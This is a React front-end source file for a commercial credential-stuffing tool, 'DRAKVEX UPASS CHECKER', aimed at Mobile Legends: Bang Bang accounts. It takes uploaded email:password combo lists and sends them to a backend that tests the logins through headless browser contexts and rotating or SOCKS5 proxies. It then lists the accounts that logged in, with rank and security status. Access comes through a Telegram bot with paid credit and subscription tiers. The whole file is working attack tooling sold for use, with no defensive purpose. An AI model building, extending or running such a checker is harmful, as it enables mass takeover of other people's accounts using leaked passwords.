import { useState, useEffect } from "react";

export default function Home() {
  // Auth state
  const [apiKey, setApiKey] = useState("");
  const [user, setUser] = useState(null);
  const [authError, setAuthError] = useState("");

  // Checker state
  const [combos, setCombos] = useState([]);
  const [checked, setChecked] = useState(0);
  const [valid, setValid] = useState(0);
  const [invalid, setInvalid] = useState(0);
  const [loading, setLoading] = useState(false);
  const [statusMsg, setStatusMsg] = useState("");

  // Settings
  const [comboFile, setComboFile] = useState("");
  const [headless, setHeadless] = useState(true);
  const [contexts, setContexts] = useState(3);
  const [proxyType, setProxyType] = useState("NONE");
  const [proxyUrl, setProxyUrl] = useState("");

  // Pricing state
  const [pricingModal, setPricingModal] = useState(false);
  const [selectedPlan, setSelectedPlan] = useState(null);

  // Load saved data from localStorage on mount
  useEffect(() => {
    const savedKey = localStorage.getItem("mlbb_api_key");
    if (savedKey) {
      setApiKey(savedKey);
      verifyApiKey(savedKey);
    }

    const saved = localStorage.getItem("mlbb_combos");
    if (saved) {
      const data = JSON.parse(saved);
      setCombos(data.combos || []);
      setChecked(data.checked || 0);
      setValid(data.valid || 0);
      setInvalid(data.invalid || 0);
    }
  }, []);

  useEffect(() => {
    localStorage.setItem(
      "mlbb_combos",
      JSON.stringify({ combos, checked, valid, invalid })
    );
  }, [combos, checked, valid, invalid]);

  // Verify API key with backend
  const verifyApiKey = async (key) => {
    try {
      const res = await fetch(`/api/telegram?apiKey=${encodeURIComponent(key)}`);
      const data = await res.json();
      if (data.valid) {
        setUser(data);
        setAuthError("");
      } else {
        setAuthError(data.error || "Invalid API key");
        setUser(null);
      }
    } catch (e) {
      setAuthError("Connection error");
    }
  };

  const handleApiKeyChange = (e) => {
    setApiKey(e.target.value);
    localStorage.setItem("mlbb_api_key", e.target.value);
    if (e.target.value) {
      verifyApiKey(e.target.value);
    } else {
      setUser(null);
    }
  };

  const openPricingModal = () => setPricingModal(true);
  const closePricingModal = () => setPricingModal(false);

  const handleFileChange = (e) => {
    const file = e.target.files[0];
    if (!file) return;
    const reader = new FileReader();
    reader.readAsText(file);
    reader.onload = (e) => {
      const text = e.target.result;
      const lines = text
        .split("\n")
        .filter((l) => l.trim().includes(":"))
        .map((l) => l.split(":").map((s) => s.trim()));
      const seen = new Set();
      const newCombos = lines
        .filter(
          ([email]) => !combos.some((c) => c.email === email) && !seen.has(email)
        )
        .map(([email, pw]) => {
          seen.add(email);
          return { email, password: pw };
        });
      setCombos((prev) => [...prev, ...newCombos]);
      setComboFile("");
    };
  };

  const startCheck = async () => {
    if (!apiKey) {
      setStatusMsg("⚠️ Please enter your API key from Telegram Bot first.");
      return;
    }
    if (!user) {
      setStatusMsg("⚠️ Invalid API key. Please verify or get a new one from Telegram Bot.");
      return;
    }
    if (combos.length === 0) {
      setStatusMsg("⚠️ No combos to check. Please upload a combo file.");
      return;
    }

    // Check credits or subscription
    if (user.pricingTier === "CRED_BASE" && user.credits <= 0) {
      setStatusMsg("⚠️ Insufficient credits. Please buy credits from pricing panel.");
      return;
    }
    if (user.pricingTier === "TIER_BASE" && !user.subscriptionActive) {
      setStatusMsg("⚠️ Subscription expired. Please renew your tier.");
      return;
    }

    setLoading(true);
    setStatusMsg("🚀 Starting check...");
    setChecked(0);
    setValid(0);
    setInvalid(0);

    const formData = new FormData();
    formData.append("total", combos.length.toString());
    formData.append("headless", headless ? "y" : "n");
    formData.append("num_contexts", contexts.toString());
    formData.append("proxy_type", proxyType);
    formData.append("proxy_url", proxyUrl || "");

    combos.forEach(({ email, password }, i) => {
      formData.append(`email${i}`, email);
      formData.append(`password${i}`, password);
    });

    try {
      const res = await fetch("/api/v1", {
        method: "POST",
        headers: {
          Authorization: `Bearer ${apiKey}`
        },
        body: formData,
      });
      const data = await res.json();

      if (!res.ok) {
        setStatusMsg(`❌ ${data.error || "Check failed"}`);
        setLoading(false);
        return;
      }

      if (data.data && Array.isArray(data.data)) {
        const hits = data.data.filter(
          (d) => d && d.status === "valid" && d.data
        );
        setValid(hits.length);
        setInvalid(combos.length - hits.length);

        const hitsDiv = document.getElementById("phantom-hits");
        if (hitsDiv) {
          hitsDiv.innerHTML = "";
          hits.forEach((hit) => {
            const panel = document.createElement("div");
            panel.className = "bg-[#1a1a2e] p-3 mb-2 rounded border border-green-500/[.3]";
            panel.innerHTML = `
              <div class="text-green-400 text-sm font-bold">
                ✅ ${hit.data.basic_info.nickname} (${hit.data.game_info.current_rank})
              </div>
              <div class="text-xs text-black/[.5] mt-1">
                V2L: ${hit.data.security_info.v2l_status} | Rank: ${hit.data.game_info.current_rank} | 
                Proxy: ${hit.proxy_used || "direct"}
              </div>
            `;
            hitsDiv.appendChild(panel);
          });
        }
      }

      setChecked(combos.length);
      // Update user credits from response
      if (data.creditsRemaining !== undefined) {
        setUser({ ...user, credits: data.creditsRemaining });
      }
      setStatusMsg(
        `✅ Check complete: ${combos.length} checked, ${valid} valid, ${invalid} invalid`
      );
    } catch (err) {
      console.error(err);
      setStatusMsg("❌ Error checking combos. See console.");
    } finally {
      setLoading(false);
    }
  };

  const pricingPlans = [
    { name: "100K Checks", type: "cred", checks: 100000, pricePhp: 400, desc: "Cred Base - 100,000 checks" },
    { name: "500K Checks", type: "cred", checks: 500000, pricePhp: 2000, desc: "Cred Base - 500,000 checks" },
    { name: "1M Checks", type: "cred", checks: 1000000, pricePhp: 4000, desc: "Cred Base - 1,000,000 checks" },
    { name: "BASIC 1 Day", type: "tier", tier: "basic", days: 1, pricePhp: 1500, desc: "Tier Base - 1 day unlimited" },
    { name: "PRO 3 Days", type: "tier", tier: "pro", days: 3, pricePhp: 2500, desc: "Tier Base - 3 days unlimited" },
    { name: "PREMIUM 7 Days", type: "tier", tier: "premium", days: 7, pricePhp: 5000, desc: "Tier Base - 7 days unlimited" },
  ];

  return (
    <div className="min-h-screen bg-black font-[family-name:var(--font-geist-sans)] text-white">
      {/* Auth Header */}
      <header className="border-b border-black/[.1] p-4 sm:p-6">
        <div className="max-w-3xl mx-auto">
          <div className="flex flex-col sm:flex-row sm:items-center sm:justify-between gap-4">
            <div>
              <h1 className="text-2xl font-bold tracking-tight">DRAKVEX UPASS CHECKER</h1>
              <p className="text-sm text-black/[.6]">MLBB Red Tool | Fixed Version V1.1</p>
            </div>

            {!apiKey ? (
              <div className="flex gap-2">
                <input
                  type="text"
                  placeholder="Enter API Key from Telegram Bot"
                  value={apiKey}
                  onChange={handleApiKeyChange}
                  className="px-3 py-2 bg-black/[.8] text-white rounded border border-black/[.3] focus:border-orange-500 w-full sm:w-64"
                />
                <button
                  onClick={openPricingModal}
                  className="px-4 py-2 bg-orange-600 hover:bg-orange-500 text-black rounded font-medium"
                >
                  💰 Pricing
                </button>
              </div>
            ) : (
              <div className="flex items-center gap-4">
                <div className="bg-[#1a1a2e] p-3 rounded border border-black/[.3]">
                  <div className="text-xs text-black/[.5] uppercase">API Key</div>
                  <div className="text-sm font-mono truncate max-w-xs">{apiKey}</div>
                </div>
                <div className="bg-[#1a1a2e] p-3 rounded border border-black/[.3]">
                  <div className="text-xs text-black/[.5] uppercase">Tier</div>
                  <div className="text-sm font-bold">
                    {user?.tier || "N/A"} ({user?.pricingTier || "NONE"})
                  </div>
                </div>
                <div className="bg-[#1a1a2e] p-3 rounded border border-black/[.3]">
                  <div className="text-xs text-black/[.5] uppercase">Credits</div>
                  <div className="text-sm font-bold text-green-400">{user?.credits || 0}</div>
                </div>
                <button
                  onClick={() => { setApiKey(""); localStorage.removeItem("mlbb_api_key"); setUser(null); }}
                  className="px-4 py-2 bg-black/[.5] hover:bg-black/[.7] text-white rounded border border-black/[.3]"
                >
                  Logout
                </button>
              </div>
            )}
          </div>

          {authError && (
            <div className="mt-3 p-3 bg-red-900/[.3] border border-red-500/[.3] rounded text-red-400 text-sm">
              ⚠️ {authError}
            </div>
          )}
        </div>
      </header>

      <main className="p-4 sm:p-6 max-w-3xl mx-auto">
        {!user && (
          <div className="text-center py-20">
            <div className="bg-[#1a1a2e] p-8 rounded-lg border border-black/[.3] inline-block">
              <h2 className="text-xl font-bold mb-4">🔐 Access Required</h2>
              <p className="text-black/[.5] mb-6">
                Please enter your API key from Telegram Bot to access the checker.
              </p>
              <p className="text-xs text-black/[.4] mb-4">
                1. Send /start to your Telegram Bot<br/>
                2. Bot will ask for your UserID<br/>
                3. Bot will generate your API key<br/>
                4. Enter it above to unlock access
              </p>
            </div>
          </div>
        )}

        {user && (
          <>
            {/* Stats Panel */}
            <div className="grid grid-cols-4 gap-3 text-sm mb-6">
              <div className="bg-[#1a1a2e] p-4 rounded border border-black/[.3]">
                <div className="text-orange-400 font-bold" id="stat-checked">{checked}</div>
                <div className="text-black/[.5] text-xs">Checked</div>
              </div>
              <div className="bg-[#1a1a2e] p-4 rounded border border-black/[.3]">
                <div className="text-green-400 font-bold" id="stat-valid">{valid}</div>
                <div className="text-black/[.5] text-xs">Valid</div>
              </div>
              <div className="bg-[#1a1a2e] p-4 rounded border border-black/[.3]">
                <div className="text-red-400 font-bold" id="stat-invalid">{invalid}</div>
                <div className="text-black/[.5] text-xs">Invalid</div>
              </div>
              <div className="bg-[#1a1a2e] p-4 rounded border border-black/[.3]">
                <div className="text-yellow-400 font-bold" id="stat-speed">0</div>
                <div className="text-black/[.5] text-xs">Speed</div>
              </div>
            </div>

            {/* Upload Section */}
            <section className="mb-8 rounded-lg p-4 sm:p-6 border border-black/[.1] rounded-t-lg">
              <h2 className="text-lg font-medium mb-4">📁 Upload Combos</h2>
              <p className="text-black/[.5] mb-4">
                Format: email:password (one per line). Already-checked accounts will be skipped.
              </p>
              <div className="border border-black/[.2] rounded p-3">
                <input
                  type="file"
                  accept=".txt,.csv"
                  onChange={handleFileChange}
                  className="w-full p-2 bg-black/[.8] text-white rounded"
                />
                <p className="text-xs text-black/[.5] cursor-pointer">
                  Drag & drop or browse files
                </p>
              </div>
              <p className="text-xs text-black/[.5] mt-2">
                {combos.length} accounts loaded · {combos.length} to check
              </p>
            </section>

            {/* Settings */}
            <section className="mb-8 rounded-lg p-4 sm:p-6 border border-black/[.1]">
              <h2 className="text-lg font-medium mb-4">⚙️ Settings</h2>
              <div className="grid grid-cols-1 sm:grid-cols-2 gap-4 mb-4">
                <div>
                  <label className="block text-sm mb-2">Headless Mode</label>
                  <label className="flex items-center gap-2 px-3 py-1.5 rounded hover:bg-black/[.1] transition-colors">
                    <input
                      type="radio"
                      name="headless"
                      value="y"
                      checked={headless}
                      onChange={(e) => setHeadless(e.target.value === "y")}
                      className="rounded border border-black/[.3] accent-orange-500"
                    />
                    <span>Yes (faster)</span>
                  </label>
                  <label className="flex items-center gap-2 px-3 py-1.5 rounded hover:bg-black/[.1] transition-colors">
                    <input
                      type="radio"
                      name="headless"
                      value="n"
                      checked={!headless}
                      onChange={(e) => setHeadless(e.target.value === "n")}
                      className="rounded border border-black/[.3] accent-orange-500"
                    />
                    <span>No (human-like)</span>
                  </label>
                </div>
                <div>
                  <label className="block text-sm mb-2">Contexts (1-10)</label>
                  <select
                    value={contexts}
                    onChange={(e) => setContexts(Number(e.target.value))}
                    className="w-full p-2 bg-black/[.8] text-white rounded"
                  >
                    {[1,2,3,4,5,6,7,8,9,10].map(n => (
                      <option key={n} value={n}>{n}</option>
                    ))}
                  </select>
                </div>
              </div>

              {/* Proxy Settings */}
              <div className="bg-[#1a1a2e] p-3 rounded border border-black/[.3]">
                <label className="block text-sm mb-2">Proxy Configuration</label>
                <select
                  value={proxyType}
                  onChange={(e) => setProxyType(e.target.value)}
                  className="w-full p-2 bg-black/[.8] text-white rounded mb-2"
                >
                  <option value="NONE">Direct IP (No Proxy)</option>
                  <option value="HTTP">HTTP Proxy</option>
                  <option value="HTTPS">HTTPS Proxy</option>
                  <option value="SOCKS5">SOCKS5 Proxy</option>
                  <option value="ROTATING_API">Rotating Proxy API</option>
                </select>
                <input
                  type="text"
                  placeholder="proxy://user:pass@host:port or rotating API URL"
                  value={proxyUrl}
                  onChange={(e) => setProxyUrl(e.target.value)}
                  className="w-full p-2 bg-black/[.8] text-white rounded text-sm"
                />
              </div>
            </section>

            {/* Check Button */}
            <section className="mb-8 rounded-lg p-4 sm:p-6 border border-black/[.1]">
              <button
                onClick={startCheck}
                disabled={loading || !apiKey || !user}
                className={`w-full py-3 rounded-lg font-medium transition-colors ${
                  loading
                    ? "bg-black/[.3] cursor-not-allow opacity-50"
                    : "bg-orange-600 hover:bg-orange-500 text-black"
                }`}
              >
                {loading
                  ? "🔄 Checking... (waiting)"
                  : `🚀 Start Check (${combos.length} accounts)`
                }
              </button>
            </section>

            {/* Recent Hits */}
            <section className="mt-8 rounded-lg p-4 sm:p-6 border border-black/[.1]">
              <h2 className="text-lg font-medium mb-4">💎 Recent Valid Hits</h2>
              <div id="phantom-hits" className="h-96 overflow-y-auto space-y-3">
                {valid > 0 ? (
                  <p className="text-black/[.5] text-center p-4">Checking...</p>
                ) : (
                  <p className="text-black/[.5] text-center p-4">Upload combos and click Check</p>
                )}
              </div>
            </section>
          </>
        )}
      </main>

      {/* Pricing Modal */}
      {pricingModal && (
        <div className="fixed inset-0 bg-black/[.8] z-50 flex items-center justify-center p-4">
          <div className="bg-[#1a1a2e] rounded-lg border border-black/[.3] p-6 sm:p-8 max-w-md w-full max-h-[90vh] overflow-y-auto">
            <h2 className="text-xl font-bold mb-6">💰 Pricing Plans</h2>
            
            <div className="space-y-3">
              {pricingPlans.map((plan) => (
                <div key={plan.name} className="p-4 rounded border border-black/[.3] hover:border-orange-500/50 transition-colors cursor-pointer group">
                  <div className="flex justify-between items-start mb-2">
                    <div>
                      <div className="text-sm font-bold">{plan.name}</div>
                      <div className="text-xs text-black/[.5]">{plan.desc}</div>
                    </div>
                    <div className="text-lg font-bold text-orange-400">₱{plan.pricePhp}</div>
                  </div>
                  <button
                    onClick={() => {
                      setSelectedPlan(plan);
                      // In production, this would integrate with payment gateway
                      setStatusMsg(`💳 Selected: ${plan.name} - ₱${plan.pricePhp}. Contact admin to complete purchase.`);
                      closePricingModal();
                    }}
                    className="w-full py-2 bg-orange-600 hover:bg-orange-500 text-black rounded font-medium text-sm"
                  >
                    Buy Now
                  </button>
                </div>
              ))}
            </div>

            <button
              onClick={closePricingModal}
              className="w-full py-2 mt-4 bg-black/[.5] hover:bg-black/[.7] text-white rounded border border-black/[.3]"
            >
              Close
            </button>
          </div>
        </div>
      )}

      <footer className="border-t border-black/[.1] p-4 text-xs text-black/[.5]">
        PHANTOM · MLBB Red Tool · 18 months together
      </footer>
    </div>
  );
}